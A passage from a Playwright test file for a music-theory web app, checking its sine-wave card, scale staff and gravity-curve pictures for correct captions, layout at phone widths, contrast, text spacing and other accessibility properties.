  assert.match((await wavesText(page))['sum-caption'], /swells \d+\.\d times a second/);
  await page.click('#gravity-stop');
  assert.deepEqual(problems, []);
  await page.close();
});

test('Sine waves card: pure tuning marks where peaks meet, and says so only when the drawing shows it', async () => {
  const { page, problems } = await open('/#gravity');
  const marks = () => page.locator('#waves-pair .wave-meet').count();
  assert.equal(await page.getAttribute('#waves-piano', 'aria-pressed'), 'true');
  assert.equal(await marks(), 0);
  assert.match((await wavesText(page))['pair-caption'], /never line up exactly/);
  await page.click('#waves-pure');
  assert.equal(await page.getAttribute('#waves-pure', 'aria-pressed'), 'true');
  assert.equal(await page.getAttribute('#waves-piano', 'aria-pressed'), 'false');
  assert.equal(await marks(), 3); // at 0, 7.6 and 15.3 thousandths
  assert.match((await wavesText(page))['pair-caption'], /3 times for every 2 .* every 7\.6 thousandths/);
  await page.locator('#gravity-circle .gnode[data-rank="8"]').click();
  assert.match((await wavesText(page))['pair-caption'], /6,561 times for every 4,096 .* past the end of this drawing/);
  assert.equal(await marks(), 0);
  await page.locator('#gravity-circle .gnode[data-rank="1"]').click();
  const home = await wavesText(page);
  assert.match(home['pair-caption'], /the tonic itself/);
  assert.match(home['sum-caption'], /never swells/);
  assert.doesNotMatch(JSON.stringify(home), /NaN|Infinity|undefined|null/);
  await page.click('#gravity-stop');
  assert.deepEqual(problems, []);
  await page.close();
});

test('Sine waves card: a tonic spelled outside the picker (F♭, from G♭7) draws', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Gb7');
  await page.click('#tab-gravity');
  await page.click('#waves-pure');
  const t = await wavesText(page);
  assert.match(t['tonic-label'], /^F♭/);
  assert.match(t['tone-label'], /^C♭/);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Sine waves card: fits a 320 px phone in both themes, with 44 px buttons and lines at 3:1', async () => {
  for (const theme of ['dark', 'light']) {
    const { page, problems } = await open('/#gravity');
    await page.setViewportSize({ width: 320, height: 800 });
    await setTheme(page, theme);
    await page.evaluate(COLOUR_KIT);
    await page.click('#waves-pure');
    const r = await page.evaluate(() => {
      const card = document.getElementById('waves');
      const line = (sel) => { const e = card.querySelector(sel); return __ratio(__rgb(getComputedStyle(e).stroke), __behind(e)); };
      return {
        wide: document.documentElement.scrollWidth,
        buttons: [...card.querySelectorAll('button')].map((b) => { const q = b.getBoundingClientRect(); return { id: b.id || b.dataset.apart, w: q.width, h: q.height }; }),
        lines: ['.wave-tonic', '.wave-tone', '.wave-meet', '.wave-sum'].map(line),
        fill: __ratio(__rgb(getComputedStyle(card.querySelector('.wave-swell')).fill), __behind(card.querySelector('.wave-swell'))),
        dashes: [getComputedStyle(card.querySelector('.wave-tonic')).strokeDasharray, getComputedStyle(card.querySelector('.wave-tone')).strokeDasharray],
        svgs: [...card.querySelectorAll('svg')].every((s) => s.getAttribute('aria-hidden') === 'true' && s.getBoundingClientRect().height > 20),
      };
    });
    assert.ok(r.wide <= 320, `${theme}: page is ${r.wide} px wide`);
    assert.equal(r.buttons.length, 2);
    for (const b of r.buttons) assert.ok(b.h >= 44 && b.w >= 44, `${theme}: ${JSON.stringify(b)}`);
    for (const c of [...r.lines, r.fill]) assert.ok(c >= 3, `${theme}: ${JSON.stringify(r)}`);
    assert.notEqual(r.dashes[0], r.dashes[1]);
    assert.ok(r.svgs);
    assert.deepEqual(problems, []);
    await page.close();
  }
});

test('Sine waves card: a link from This tone leads down to it and one leads back, clear of the sticky header', async () => {
  for (const width of [320, 1280]) {
    const { page, problems } = await open('/#gravity');
    await page.setViewportSize({ width, height: 800 });
    await page.emulateMedia({ reducedMotion: 'reduce' });
    await page.locator('#gravity-circle .gnode[tabindex="0"]').focus();
    for (let i = 0; i < 4; i++) await page.keyboard.press('ArrowRight');
    const clear = (sel) => page.evaluate((s) => {
      const r = document.querySelector(s).getBoundingClientRect();
      return r.top >= document.querySelector('.app-header').getBoundingClientRect().bottom && r.top < innerHeight;
    }, sel);
    for (const id of ['to-waves', 'waves-back']) {
      const box = await page.locator(`#${id}`).boundingBox();
      assert.ok(box.height >= 44, `${id} is ${box.height} px tall`);
    }
    await page.click('#to-waves');
    assert.equal(await page.evaluate(() => document.activeElement.id), 'h-waves');
    assert.ok(await clear('#h-waves'), `${width}: heading hidden`);
    assert.equal(new URL(page.url()).hash, '#gravity');
    await page.click('#waves-back');
    assert.equal(await page.evaluate(() => document.activeElement.dataset.rank), '5', 'back on the tone you left');
    assert.ok(await clear('#gravity-layout-circle'), `${width}: figure hidden`);
    assert.deepEqual(problems, []);
    await page.close();
  }
});

// David (2026-12-26): the card is back as pictures only.
test('Sine waves card: pictures and words only, with nothing that makes or offers a sound', async () => {
  const { page, problems } = await open('/#gravity');
  assert.deepEqual(await page.locator('#waves button').evaluateAll((all) => all.map((b) => b.id)), ['waves-piano', 'waves-pure']);
  assert.doesNotMatch(await page.textContent('#waves'), /[▶■]|\bPlay|\bPress\b|to hear|\blisten/i);
  await page.locator('#waves figure.waves-swell').first().click();
  await page.click('#waves-pure');
  assert.equal(await page.evaluate(async () => (await import('/js/main.js')).app.transport.isPlaying()), false);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Sine waves card: four labeled beat pictures, in even rows at every width, that don’t look like buttons', async () => {
  const { page, problems } = await open('/#gravity');
  for (const width of [320, 700, 900, 1280]) {
    await page.setViewportSize({ width, height: 800 });
    const r = await page.evaluate(() => {
      const all = [...document.querySelectorAll('#waves figure.waves-swell')];
      const rows = {};
      for (const f of all) { const y = Math.round(f.getBoundingClientRect().top); rows[y] = (rows[y] ?? 0) + 1; }
      return {
        rows: Object.values(rows),
        words: all.map((f) => f.querySelector('figcaption').textContent.replace(/\s+/g, ' ').trim()),
        drawn: all.every((f) => f.querySelector('path.wave-swell')?.getAttribute('d')),
        pointer: all.some((f) => getComputedStyle(f).cursor === 'pointer'),
      };
    });
    assert.equal(new Set(r.rows).size, 1, `${width}: ${r.rows}`);
    assert.deepEqual(r.words, ['Slow beats 2 a second apart', 'Fast beats 8 a second apart', 'Rough 30 a second apart', 'Two tones 130 a second apart']);
    assert.ok(r.drawn && !r.pointer);
  }
  assert.deepEqual(problems, []);
  await page.close();
});

// One wave, labeled (David, 2026-12-26).
const oneWave = (page) => page.evaluate(() => {
  const box = document.querySelector('#waves .one-wave');
  const svg = box.querySelector('svg');
  return {
    heading: box.querySelector('h3').textContent, intro: box.querySelector('p').textContent.replace(/\s+/g, ' ').trim(),
    labels: [...svg.querySelectorAll('text')].map((t) => t.textContent).join(' | '),
    terms: [...box.querySelectorAll('dt')].map((t) => t.textContent),
    words: box.querySelector('dl').textContent.replace(/\s+/g, ' '), hidden: svg.getAttribute('aria-hidden'),
  };
});

test('Sine waves card: one labeled wave at the top, with the same facts in words and a citation for each', async () => {
  const { page, problems } = await open();
  await page.click('#tab-gravity'); // hidden when first drawn, so it has to draw once it shows
  await page.waitForSelector('#waves .one-wave svg text');
  let w = await oneWave(page);
  assert.equal(w.heading, 'One wave, labeled');
  assert.equal(w.intro, 'The tonic, C, drawn over time: left to right is two and a half cycles.');
  for (const label of ['One period', '3.8 thousandths of a second', 'Amplitude', 'Still air', 'Peak', 'Trough']) assert.ok(w.labels.includes(label), `${label}: ${w.labels}`);
  assert.deepEqual(w.terms, ['Peak and trough', 'Amplitude', 'Period', 'Frequency']);
  assert.match(w.words, /squeezed most at a peak and spread most at a trough \(Moebs et al\., 2016, Section 17\.1\)/);
  assert.match(w.words, /taller wave sounds louder \(Moebs et al\., 2016, Sections 15\.1, 17\.3\)/);
  assert.match(w.words, /3\.8 thousandths of a second for this C \(Moebs et al\., 2016, Section 15\.1\)/);
  assert.match(w.words, /261\.6 for this C, also written 261\.6 Hz/);
  assert.equal(w.hidden, 'true');
  await page.selectOption('#gravity-tonic', 'D');
  w = await oneWave(page);
  assert.match(w.intro, /^The tonic, D,/);
  assert.match(w.labels, /3\.4 thousandths/);
  assert.match(w.words, /293\.7 for this D/);
  await page.locator('#gravity-circle .gnode[data-rank="5"]').click();
  assert.match((await oneWave(page)).intro, /^The tonic, D,/, 'the wave stays the tonic’s');
  await page.click('#gravity-stop');
  assert.deepEqual(problems, []);
  await page.close();
});

test('Sine waves card: the one wave’s labels stay inside the drawing and clear of its lines and each other', async () => {
  const { page, problems } = await open('/#gravity');
  const faults = () => page.evaluate(() => {
    const svg = document.querySelector('#waves .one-wave svg');
    const W = svg.clientWidth, H = svg.clientHeight;
    const boxes = [...svg.querySelectorAll('text')].map((t) => ({ t: t.textContent, b: t.getBBox() }));
    const out = boxes.filter(({ b }) => b.x < -0.5 || b.x + b.width > W + 0.5 || b.y < 0 || b.y + b.height > H).map((o) => `outside: ${o.t}`);
    boxes.forEach((a, i) => boxes.slice(i + 1).forEach((c) => {
      if (a.b.x < c.b.x + c.b.width && c.b.x < a.b.x + a.b.width && a.b.y < c.b.y + c.b.height - 3 && c.b.y < a.b.y + a.b.height - 3) out.push(`overlap: ${a.t} / ${c.t}`);
    }));
    for (const line of svg.querySelectorAll('path, line')) {
      for (let l = 0; l <= line.getTotalLength(); l += 2) {
        const q = line.getPointAtLength(l);
        for (const { t, b } of boxes) if (q.x > b.x + 1 && q.x < b.x + b.width - 1 && q.y > b.y + 4 && q.y < b.y + b.height - 4) out.push(`crossed: ${t}`);
      }
    }
    return { out: [...new Set(out)], count: boxes.length, W, page: document.documentElement.scrollWidth - document.documentElement.clientWidth };
  });
  for (const spaced of [false, true]) {
    if (spaced) {
      await page.evaluate(() => {
        const sheet = new CSSStyleSheet();
        sheet.replaceSync('* { line-height: 1.5 !important; letter-spacing: .12em !important; word-spacing: .16em !important } p { margin-bottom: 2em !important }');
        document.adoptedStyleSheets = [sheet];
      });
    }
    for (const width of [320, 390, 700, 1280]) {
      await page.setViewportSize({ width, height: 800 });
      await page.waitForTimeout(150);
      const r = await faults();
      assert.ok(r.count >= 6, JSON.stringify(r));
      assert.deepEqual(r.out, [], `${width} px${spaced ? ', spaced' : ''}: ${JSON.stringify(r)}`);
      assert.ok(r.page <= 0, `${width}: page scrolls sideways by ${r.page}`);
    }
  }
  assert.deepEqual(problems, []);
  await page.close();
});

// Reflow with the reader's own text spacing (WCAG 1.4.10 and 1.4.12), with and
// without a visible scrollbar: a desktop browser at 400% zoom shows one.
for (const bar of [false, true]) {
  test(`no view scrolls sideways at 320 px with WCAG 1.4.12 text spacing${bar ? ', beside a visible scrollbar' : ''}`, async () => {
    const own = await chromium.launch(bar ? { ignoreDefaultArgs: ['--hide-scrollbars'] } : {});
    try {
      const page = await own.newPage({ viewport: { width: 320, height: 800 } });
      page.setDefaultTimeout(5000);
      for (const path of ['/#practice', '/#gravity', '/#learn', '/#reference', '/accessibility.html']) {
        await page.goto('about:blank');
        const res = await page.goto(server.url + path);
        assert.equal(res.status(), 200, path);
        if (path !== '/accessibility.html') {
          await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0);
          await page.evaluate(() => document.fonts.ready);
          const menu = await page.evaluate(() => {
            const tabs = [...document.querySelectorAll('.tab')];
            return { rows: new Set(tabs.map((t) => t.offsetTop)).size, need: tabs.reduce((n, t) => n + t.getBoundingClientRect().width, 0), room: document.querySelector('.tabs').clientWidth, fonts: [...new Set([...document.fonts].filter((f) => f.status === 'loaded').map((f) => f.family))], least: Math.min(...tabs.map((t) => t.getBoundingClientRect().width)) };
          });
          assert.equal(menu.rows, 1, `${path}: with ordinary spacing the menu stays on one row: ${JSON.stringify(menu)}`);
          assert.ok(menu.least >= 44, JSON.stringify(menu));
        }
        await page.evaluate(() => {
          document.querySelectorAll('details').forEach((d) => { d.open = true; });
          const sheet = new CSSStyleSheet();
          sheet.replaceSync('* { line-height: 1.5 !important; letter-spacing: .12em !important; word-spacing: .16em !important } p { margin-bottom: 2em !important }');
          document.adoptedStyleSheets = [sheet];
        });
        const r = await page.evaluate(() => {
          const room = document.documentElement.clientWidth;
          return {
            room, wide: document.documentElement.scrollWidth,
            past: [...document.querySelectorAll('.tab, .card, .control-row, select, .btn')].filter((e) => e.offsetParent && e.getBoundingClientRect().right > room + 0.5).map((e) => e.id || e.className),
          };
        });
        if (bar) assert.ok(r.room < 320, 'the scrollbar takes room');
        assert.ok(r.wide <= r.room, `${path}: page is ${r.wide} px wide in ${r.room}`);
        assert.deepEqual(r.past, [], path);
      }
    } finally { await own.close(); }
  });
}

test('Sine waves card: its links land clear of the header however tall the reader’s text spacing makes it', async () => {
  const { page, problems } = await open('/#gravity');
  await page.setViewportSize({ width: 320, height: 800 });
  await page.emulateMedia({ reducedMotion: 'reduce' });
  await page.evaluate(() => {
    const sheet = new CSSStyleSheet();
    sheet.replaceSync('* { line-height: 1.5 !important; letter-spacing: .12em !important; word-spacing: .16em !important } p { margin-bottom: 2em !important }');
    document.adoptedStyleSheets = [sheet];
  });
  const clear = (sel) => page.evaluate((q) => {
    const top = document.querySelector(q).getBoundingClientRect().top;
    const bar = document.querySelector('.app-header').getBoundingClientRect().bottom;
    return { ok: top >= bar && top < innerHeight, top, bar };
  }, sel);
  for (const [link, target] of [['#to-waves', '#h-waves'], ['#waves-back', '#gravity-layout-circle']]) {
    await page.click(link);
    const r = await clear(target);
    assert.ok(r.ok, `${target}: ${JSON.stringify(r)}`);
  }
  assert.deepEqual(problems, []);
  await page.close();
});

// Some browsers round every letter up to a whole pixel, which makes the four
// names 232 px wide instead of 213; a scrollbar takes 15 px more.
test('phones: the menu stays on one row in browsers that draw wider letters, beside a scrollbar', async () => {
  const own = await chromium.launch({ ignoreDefaultArgs: ['--hide-scrollbars'] });
  try {
    const page = await own.newPage({ viewport: { width: 320, height: 800 } });
    await page.goto(`${server.url}/#practice`);
    await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0);
    await page.evaluate(() => document.fonts.ready);
    for (const width of [320, 340, 341, 360, 361, 390, 400, 401, 430, 431]) {
      await page.setViewportSize({ width, height: 800 });
      const menu = await page.evaluate(() => {
        const tabs = [...document.querySelectorAll('.tab')];
        const text = (t) => { const r = document.createRange(); r.selectNodeContents(t); return r.getBoundingClientRect().width; };
        tabs.forEach((t) => { t.style.letterSpacing = ''; });
        const size = parseFloat(getComputedStyle(tabs[0]).fontSize);
        const letters = tabs.reduce((n, t) => n + t.textContent.trim().length, 0);
        const short = 232 * (size / 15) - tabs.reduce((n, t) => n + text(t), 0);
        tabs.forEach((t) => { t.style.letterSpacing = `${Math.max(0, short / letters)}px`; });
        const box = tabs.map((t) => t.getBoundingClientRect());
        return { rows: new Set(tabs.map((t) => t.offsetTop)).size, widths: box.map((b) => Math.round(b.width)), heights: box.map((b) => Math.round(b.height)), room: document.querySelector('.tabs').clientWidth };
      });
      assert.equal(menu.rows, 1, `${width} px: ${JSON.stringify(menu)}`);
      assert.ok(Math.min(...menu.widths, ...menu.heights) >= 44, `${width} px: ${JSON.stringify(menu)}`);
    }
  } finally { await own.close(); }
});

// Scale on the staff (David, 2026-12-22).
const scaleStaff = (page) => page.evaluate(() => {
  const svg = document.querySelector('#scale-staff svg');
  return {
    name: document.getElementById('scale-staff-name').textContent, hint: document.getElementById('scale-staff-hint').textContent,
    label: svg?.getAttribute('aria-label') ?? '', clefs: svg?.querySelectorAll('.staff-clef').length ?? 0,
    heads: svg?.querySelectorAll('.staff-head').length ?? 0, rings: svg?.querySelectorAll('.staff-ring').length ?? 0,
    ranks: [...(svg?.querySelectorAll('.gravity-dot') ?? [])].map((t) => t.dataset.rank).join(' '),
    degrees: [...(svg?.querySelectorAll('.staff-degree') ?? [])].map((t) => t.textContent).join(' '),
    rows: [...(svg?.querySelectorAll('.staff-row-name') ?? [])].map((t) => t.textContent).join(' '),
  };
});

test('Scale on the staff: a grand staff under the keyboard that transposes with the chord, scale, start note and drone', async () => {
  const { page, problems } = await open('/#practice');
  let s = await scaleStaff(page);
  assert.equal(s.name, 'C Lydian');
  assert.deepEqual([s.clefs, s.heads, s.rings], [2, 16, 10], 'both staves, 8 notes a hand, chord tones C E G B C ringed');
  assert.equal(s.ranks, '1 3 5 7 2 4 6 1');
  // Both kinds of number, each row named (David, 2026-12-22): degrees against the major scale.
  assert.equal(s.degrees, '1 2 3 ♯4 5 6 7 8');
  assert.equal(s.rows, 'Degree Gravity');
  assert.match(s.hint, /Degree compares each note with the C major scale/);
  assert.match(s.hint, /In the gravity curve, the valley is home \(C\): the higher and lighter the ball, the further from home\. Hollow balls, above the dashed line, are outside C Lydian/);
  assert.match(s.hint, /order, not a measured pull/);
  assert.match(s.label, /^Right hand, treble staff: C4 degree 1, rank 1, chord tone; D4 degree 2, rank 3; .*F sharp 4 degree sharp 4, rank 7; .*C5 degree 8, rank 1, chord tone\. Left hand, bass staff: the same notes, C3 to C4\.$/);
  assert.equal(await page.getAttribute('#show-notation', 'aria-pressed'), 'false', 'no switch needed');
  assert.ok(await page.evaluate(() => document.getElementById('keyboard').compareDocumentPosition(document.getElementById('scale-staff')) & Node.DOCUMENT_POSITION_FOLLOWING), 'after the keyboard');

  // "Start on" is the Lydian tonic at first, as Play scale is; the hint names the mode from the root.
  await enterChord(page, 'Ebm7');
  await page.waitForFunction(() => /^G♭/.test(document.getElementById('scale-staff-name').textContent));
  s = await scaleStaff(page);
  assert.equal(s.name, 'G♭ Lydian');
  assert.match(s.hint, /^From the chord root these notes are E♭ Dorian: /);
  assert.match(s.label, /treble staff: G flat 4 degree 1, rank 9, chord tone; A flat 4 degree 2, rank 11; .*the same notes, G flat 2 to G flat 3/);

  await page.selectOption('#start-on', 'root');
  s = await scaleStaff(page);
  assert.equal(s.name, 'E♭ Dorian');
  assert.doesNotMatch(s.hint, /From the chord root/);
  assert.match(s.label, /treble staff: E flat 4 degree 1, rank 1, chord tone; F4 degree 2, rank 3; G flat 4 degree flat 3/);
  assert.equal(s.degrees, '1 2 ♭3 4 5 6 ♭7 8', 'Dorian, against E♭ major');
  assert.match(s.hint, /with the E♭ major scale/);

  await page.selectOption('#chord-root', 'G');
  await page.waitForFunction(() => /^G /.test(document.getElementById('scale-staff-name').textContent));
  assert.match((await scaleStaff(page)).label, /G4 degree 1, rank 1, chord tone; A4 degree 2, rank 3; B flat 4/, 'transposed to G');

  const before = (await scaleStaff(page)).label;
  await page.locator('#ladder .ladder-card').nth(1).click();
  assert.notEqual((await scaleStaff(page)).label, before, 'follows the chosen scale');

  await page.locator('#ladder .ladder-card').nth(0).click();
  const ranks = (await scaleStaff(page)).ranks;
  await page.selectOption('#drone-on', 'tonic');
  s = await scaleStaff(page);
  assert.notEqual(s.ranks, ranks, 'ranks count from the drone note');
  assert.match(s.hint, /home \(B♭\)/);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Scale on the staff: a root outside the scale starts on the Lydian tonic and says so', async () => {
  const { page } = await open('/#practice');
  await page.selectOption('#start-on', 'root');
  let found = false;
  for (const chord of ['Cm7b5', 'C7', 'Caug', 'Cm7', 'C7b9']) {
    await enterChord(page, chord);
    await page.waitForTimeout(60);
    for (const card of await page.locator('#ladder .ladder-card').all()) {
      await card.click();
      if (!/isn't in this scale/.test(await card.textContent())) continue;
      found = true;
      const s = await scaleStaff(page);
      assert.equal(s.heads > 0, true);
      assert.match(s.hint, /^C isn’t in this scale, so it starts on the Lydian tonic, /);
    }
  }
  assert.ok(found, 'some scale leaves the root out');
  await page.close();
});

test('Scale on the staff: fits a 390 px phone; at 320 px it scrolls in its own box, by keyboard too; ranks stay readable', async () => {
  const { page, problems } = await open('/#practice');
  const at = async (width) => {
    await page.setViewportSize({ width, height: 800 });
    await page.waitForTimeout(150);
    return page.evaluate(() => {
      const box = document.getElementById('scale-staff'), svg = box.querySelector('svg');
      return { page: document.documentElement.scrollWidth, room: document.documentElement.clientWidth, over: box.scrollWidth - box.clientWidth, tab: box.getAttribute('tabindex'), svg: svg.getBoundingClientRect().width, box: box.clientWidth, rank: svg.querySelector('.gravity-dot').getBoundingClientRect().height };
    });
  };
  for (const w of [1280, 768, 390]) {
    const r = await at(w);
    assert.ok(r.page <= r.room && r.over <= 1 && r.tab === null, `${w}: ${JSON.stringify(r)}`);
  }
  const small = await at(320);
  assert.ok(small.page <= small.room && small.over > 1 && small.tab === '0', JSON.stringify(small));
  assert.ok(small.rank >= 8, `gravity dots draw ${small.rank} px tall`);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Scale on the staff: in Windows high contrast the notes and lines take the reader’s own colours', async () => {
  const { page } = await open('/#practice');
  for (const colorScheme of ['dark', 'light']) {
    await page.emulateMedia({ forcedColors: 'active', colorScheme });
    const seen = await page.evaluate(() => {
      const probe = Object.assign(document.createElement('p'), { className: 'hint', textContent: 'x' });
      document.body.append(probe);
      const text = getComputedStyle(probe).color;
      probe.remove();
      const of = (sel, prop) => getComputedStyle(document.querySelector(`#scale-staff ${sel}`))[prop];
      return { text, drawn: [of('.staff-head', 'fill'), of('.gravity-dot', 'fill'), of('.staff-ring', 'stroke'), of('.staff-lines line', 'stroke')] };
    });
    assert.deepEqual(seen.drawn, Array(4).fill(seen.text), `${colorScheme}: ${JSON.stringify(seen)}`);
  }
  await page.close();
});

test('scale cards: with notation on, a line says how to read the gravity curve', async () => {
  const { page } = await open('/#practice');
  assert.equal(await page.isVisible('#ladder-numbers'), false);
  await notationOn(page);
  assert.equal(await page.isVisible('#ladder-numbers'), true);
  assert.match(await page.textContent('#ladder-numbers'), /curve under each staff is gravity.*the higher and lighter the ball, the further from home\. Hollow balls, above the dashed line, are outside/s);
  await page.click('#show-notation');
  assert.equal(await page.isVisible('#ladder-numbers'), false);
  await page.close();
});

// The staff follows the sound (David, 2026-12-22, "Light up played notes").
const watchStaff = (page) => page.evaluate(() => {
  window.__lit = [];
  new MutationObserver(() => {
    const now = [...document.querySelectorAll('#scale-staff .staff-now.is-now')].map((r) => r.dataset.column).join(',');
    if (now !== window.__lit.at(-1)) window.__lit.push(now);
  }).observe(document.getElementById('scale-staff'), { subtree: true, childList: true, attributes: true, attributeFilter: ['class'] });
});
const litNow = (page) => page.evaluate(() => [...document.querySelectorAll('#scale-staff .staff-now.is-now')].map((r) => r.dataset.column).join(','));

test('Scale on the staff: each note lights in order as the scale plays, stays until the next, and clears on Stop', async () => {
  const { page, problems } = await open('/#practice');
  await enterChord(page, 'Ebm7'); // plays from G♭3: the staff lights by place in the scale, not by octave
  await page.fill('#bpm-number', '200');
  await page.press('#bpm-number', 'Enter');
  await watchStaff(page);
  await page.click('#play-scale');
  await page.waitForFunction(() => window.__lit.filter(Boolean).length >= 8, null, { timeout: 9000 });
  assert.deepEqual((await page.evaluate(() => window.__lit)).filter(Boolean).slice(0, 8), ['0', '1', '2', '3', '4', '5', '6', '7'], 'one column at a time, 1 to 8, with no gaps');
  await page.click('#stop');
  await page.waitForTimeout(150);
  assert.equal(await litNow(page), '', 'cleared');
  await page.waitForTimeout(400);
  assert.equal(await litNow(page), '', 'and stays clear');
  assert.deepEqual(problems, []);
  await page.close();
});

test('Scale on the staff: a pressed key and a chord light their notes; a key outside the scale lights nothing', async () => {
  const { page } = await open('/#practice');
  await watchStaff(page);
  const press = async (midi) => { await page.evaluate(() => { window.__lit = []; }); const key = page.locator(`#keyboard .key[data-midi="${midi}"]`); await key.scrollIntoViewIfNeeded(); const b = await key.boundingBox(); await page.mouse.click(b.x + b.width / 2, b.y + b.height - 8); }; // the foot of a white key: black keys cover the top
  await press(52);
  await page.waitForFunction(() => window.__lit.includes('2'), null, { timeout: 5000 });
  await page.waitForFunction(() => !document.querySelector('#scale-staff .staff-now.is-now'), null, { timeout: 3000 });
  await press(60);
  await page.waitForFunction(() => window.__lit.includes('0,7'), null, { timeout: 5000 });
  await page.waitForFunction(() => !document.querySelector('#scale-staff .staff-now.is-now'), null, { timeout: 3000 });
  await press(53); // F natural: C Lydian has F♯
  await page.waitForTimeout(400);
  assert.deepEqual((await page.evaluate(() => window.__lit)).filter(Boolean), []);
  await page.click('#chord-loop');
  await page.waitForFunction(() => window.__lit.includes('0,2,4,6,7'), null, { timeout: 5000 });
  await page.click('#stop');
  await page.close();
});

test('Scale on the staff: nothing lights when motion is reduced', async () => {
  const { page } = await open('/#practice');
  await page.emulateMedia({ reducedMotion: 'reduce' });
  await watchStaff(page);
  await page.click('#play-scale');
  await playing(page);
  await page.waitForTimeout(900);
  assert.deepEqual((await page.evaluate(() => window.__lit)).filter(Boolean), []);
  await page.close();
});

test('Scale on the staff: on a small phone the staff scrolls inside its box to keep the lit note in view', async () => {
  const { page } = await open('/#practice');
  await page.setViewportSize({ width: 320, height: 800 });
  await page.fill('#bpm-number', '200');
  await page.press('#bpm-number', 'Enter');
  await watchStaff(page);
  await page.click('#play-scale');
  await page.waitForFunction(() => window.__lit.includes('7'), null, { timeout: 9000 });
  const r = await page.evaluate(() => {
    const box = document.getElementById('scale-staff').getBoundingClientRect(), last = document.querySelector('#scale-staff .staff-now[data-column="7"]').getBoundingClientRect();
    return { scrolled: document.getElementById('scale-staff').scrollLeft, right: last.right, box: box.right, page: document.documentElement.scrollLeft };
  });
  assert.ok(r.scrolled > 0 && r.right <= r.box + 1 && r.page === 0, JSON.stringify(r));
  await page.close();
});

// Gravity is a picture, degrees and chord tones are numbers (David, 2026-12-22,
// "Build curve and weight"): a curve under a scale, a weight ball beside a chord note.
const gravityMarks = (page, sel) => page.$$eval(sel, (svgs) => svgs.map((svg) => {
  const box = (e) => { const r = e.getBoundingClientRect(); return { left: r.left, right: r.right, top: r.top, bottom: r.bottom }; };
  const label = svg.getAttribute('aria-label');
  return {
    said: [...label.matchAll(/ rank (\d+)/g)].map((m) => +m[1]), curve: !!svg.querySelector('.gravity-curve'), numbers: svg.querySelectorAll('.staff-rank').length,
    dots: [...svg.querySelectorAll('.gravity-dot')].map((d) => ({ rank: +d.dataset.rank, out: d.classList.contains('is-out'), r: +d.getAttribute('r'), y: +d.getAttribute('cy') })),
    edge: +(svg.querySelector('.gravity-edge')?.getAttribute('y1') ?? NaN),
    rings: [...svg.querySelectorAll('.gravity-ring')].map(box), heads: [...svg.querySelectorAll('.staff-ring, .staff-degree')].map(box), area: svg.querySelector('.gravity-area') ? box(svg.querySelector('.gravity-area')) : null,
  };
}));
const checkMarks = (list, where) => list.forEach((s, i) => {
  const at = `${where} ${i}: ${JSON.stringify(s).slice(0, 500)}`;
  const hit = (a, b) => Math.min(a.right, b.right) - Math.max(a.left, b.left) > 1 && Math.min(a.bottom, b.bottom) - Math.max(a.top, b.top) > 1;
  if (!s.said.length) { assert.equal(s.dots.length, 0, at); return; }
  const sort = (l) => [...l].sort((a, b) => a - b);
  assert.deepEqual(sort(s.dots.map((d) => d.rank)), sort(s.said), at);
  assert.equal(s.numbers, 0, `no gravity number to confuse with a degree: ${at}`);
  for (const d of s.dots) assert.equal(d.out, d.rank > 7, at);
  for (const a of s.dots) for (const b of s.dots) if (a.rank < b.rank) assert.ok(a.r > b.r && (!s.curve || a.y > b.y), at); // lighter further out, and higher on a curve
  if (s.curve) for (const d of s.dots) assert.ok(d.out ? d.y < s.edge : d.y > s.edge, at);
  assert.equal(s.rings.length, s.dots.length, `the same ball in a ring everywhere: ${at}`);
  assert.ok(s.rings.every((a, j) => s.rings.slice(j + 1).every((b) => !hit(a, b))), `balls apart: ${at}`);
  if (s.area) assert.ok(s.heads.every((h) => !hit(h, s.area) && s.rings.every((r) => !hit(h, r))), `curve and balls clear of the notes and degrees: ${at}`);
});

test('gravity pictures: every rank on a staff is a weight ball, on a curve or beside its note; chord-tone numbers stay numbers', async () => {
  const { page, problems } = await open('/#practice');
  await notationOn(page);
  for (const chord of ['Ebm7', 'C7b9', 'Bbmaj7']) {
    await enterChord(page, chord);
    const list = await gravityMarks(page, '#view-practice svg.staff, #view-practice svg.staff-line-view');
    assert.ok(list.length > 8 && list.some((s) => s.curve) && list.some((s) => !s.curve), 'both pictures are on the page');
    checkMarks(list, chord);
  }
  assert.match(await page.textContent('#voicings-weights'), /heavier the ball, the closer to home/);
  await page.setViewportSize({ width: 320, height: 800 });
  await page.waitForTimeout(150);
  checkMarks(await gravityMarks(page, '#scale-staff svg'), 'phone');
  await page.goto(`${page.url().split('#')[0]}#learn`);
  await page.waitForSelector('#view-learn .learn-staff svg');
  const learn = await gravityMarks(page, '#view-learn .learn-staff svg');
  assert.ok(learn.some((s) => s.dots.length) && learn.some((s) => s.numbers), 'Learn has both weight balls and chord-tone numbers');
  checkMarks(learn, 'learn');
  assert.deepEqual(problems, []);
  await page.close();
});

test('gravity pictures: the seven scales’ highest hills climb from ingoing to outgoing', async () => {
  const { page } = await open('/#practice');
  await notationOn(page);
  const cards = await gravityMarks(page, '#ladder svg.staff-line-view');
  assert.deepEqual(cards.map((s) => Math.max(...s.dots.map((d) => d.rank))), [7, 8, 9, 10, 10, 11, 12]);
  await page.close();
});

test('gravity pictures: dots, curve, rings and the dashed line keep at least 3:1 in both themes', async () => {
  const { page } = await open('/#practice');
  await notationOn(page);
  for (let i = 0; i < 2; i += 1) {
    const r = await page.evaluate(() => {
      const ctx = Object.assign(document.createElement('canvas'), { width: 1, height: 1 }).getContext('2d', { willReadFrequently: true });
      const lum = (c) => { ctx.clearRect(0, 0, 1, 1); ctx.fillStyle = c; ctx.fillRect(0, 0, 1, 1); const [r, g, b] = [...ctx.getImageData(0, 0, 1, 1).data].slice(0, 3).map((v) => { const x = v / 255; return x <= 0.04045 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4; }); return 0.2126 * r + 0.7152 * g + 0.0722 * b; };
      const ratio = (a, b) => { const [x, y] = [lum(a), lum(b)].sort((m, n) => n - m); return (x + 0.05) / (y + 0.05); };
      const surface = getComputedStyle(document.documentElement).getPropertyValue('--surface').trim();
      const of = (s, p) => ratio(getComputedStyle(document.querySelector(s))[p], surface);
